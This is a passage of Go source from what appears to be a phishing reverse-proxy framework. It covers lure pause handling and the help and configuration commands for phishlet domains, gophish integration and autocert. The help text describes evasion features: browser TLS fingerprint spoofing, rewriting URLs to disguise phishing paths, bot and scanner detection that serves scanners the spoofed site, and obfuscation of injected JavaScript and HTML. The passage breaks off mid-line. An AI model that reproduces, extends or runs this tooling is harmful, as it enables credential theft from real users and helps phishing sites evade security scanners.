		t_cur := time.Now()

		snap := t.cfg.GetLuresSnapshot()
		for n := range snap {
			l := snap[n]
			if l.PausedUntil > 0 {
				l_id := ""
				ids := t.cfg.GetLureIdsSnapshot()
				if n < len(ids) {
					l_id = ids[n]
				}
				t_pause := time.Unix(l.PausedUntil, 0)
				if t_pause.After(t_cur) {
					pausedLures[l_id] = l.PausedUntil
				} else {
					if _, ok := pausedLures[l_id]; ok {
						log.Info("[%s] lure (%d) is now active", l.Phishlet, n)
					}
					pausedLures[l_id] = 0
					l.PausedUntil = 0
					_ = t.cfg.SetLure(n, l)
				}
			}
		}

		time.Sleep(500 * time.Millisecond)
	}
}

func (t *Terminal) createHelp() {
	h, _ := NewHelp()
	h.AddCommand("config", "general", "manage general configuration", "Shows values of all configuration variables and allows to change them.", LAYER_TOP,
		readline.PcItem("config", readline.PcItem("domain"), readline.PcItem("ipv4", readline.PcItem("external"), readline.PcItem("bind")), readline.PcItem("unauth_url"), readline.PcItem("autocert", readline.PcItem("on"), readline.PcItem("off")),
			readline.PcItem("fingerprint", readline.PcItem("chrome"), readline.PcItem("firefox"), readline.PcItem("safari"), readline.PcItem("ios"), readline.PcItem("randomized"), readline.PcItem("off")),
			readline.PcItem("rewrite_urls", readline.PcItem("true"), readline.PcItem("false")),
			readline.PcItem("botguard", readline.PcItem("true"), readline.PcItem("false")),
			readline.PcItem("obfuscation", readline.PcItem("javascript", readline.PcItem("off"), readline.PcItem("low"), readline.PcItem("medium"), readline.PcItem("high"), readline.PcItem("ultra")),
				readline.PcItem("html", readline.PcItem("true"), readline.PcItem("false"))),
			readline.PcItem("gophish", readline.PcItem("admin_url"), readline.PcItem("api_key"), readline.PcItem("insecure", readline.PcItem("true"), readline.PcItem("false")), readline.PcItem("test"))))
	h.AddSubCommand("config", nil, "", "show all configuration variables")
	h.AddSubCommand("config", []string{"domain"}, "domain <domain>", "set base domain for all phishlets (e.g. evilsite.com)")
	h.AddSubCommand("config", []string{"ipv4"}, "ipv4 <ipv4_address>", "set ipv4 external address of the current server")
	h.AddSubCommand("config", []string{"ipv4", "external"}, "ipv4 external <ipv4_address>", "set ipv4 external address of the current server")
	h.AddSubCommand("config", []string{"ipv4", "bind"}, "ipv4 bind <ipv4_address>", "set ipv4 bind address of the current server")
	h.AddSubCommand("config", []string{"unauth_url"}, "unauth_url <url>", "change the url where all unauthorized requests will be redirected to")
	h.AddSubCommand("config", []string{"autocert"}, "autocert <on|off>", "enable or disable the automated certificate retrieval from letsencrypt")
	h.AddSubCommand("config", []string{"fingerprint"}, "fingerprint <chrome|firefox|safari|ios|randomized|off>", "set outbound TLS fingerprint to impersonate a browser (enables http/2 upstream)")
	h.AddSubCommand("config", []string{"rewrite_urls"}, "rewrite_urls <true|false>", "disguise phishing paths/query params in served HTML as /r/<token>")
	h.AddSubCommand("config", []string{"botguard"}, "botguard <true|false>", "enable passive bot/scanner detection (flagged requests are served the spoofed website)")
	h.AddSubCommand("config", []string{"obfuscation", "javascript"}, "obfuscation javascript <off|low|medium|high|ultra>", "obfuscate injected JavaScript with increasing strength")
	h.AddSubCommand("config", []string{"obfuscation", "html"}, "obfuscation html <true|false>", "strip HTML comments and collapse inter-tag whitespace in proxied pages")
	h.AddSubCommand("config", []string{"gophish", "admin_url"}, "gophish admin_url <url>", "set up the admin url of a gophish instance to communicate with (e.g. https://gophish.domain.com:7777)")
	h.AddSubCommand("config", []string{"gophish", "api_key"}, "gophish api
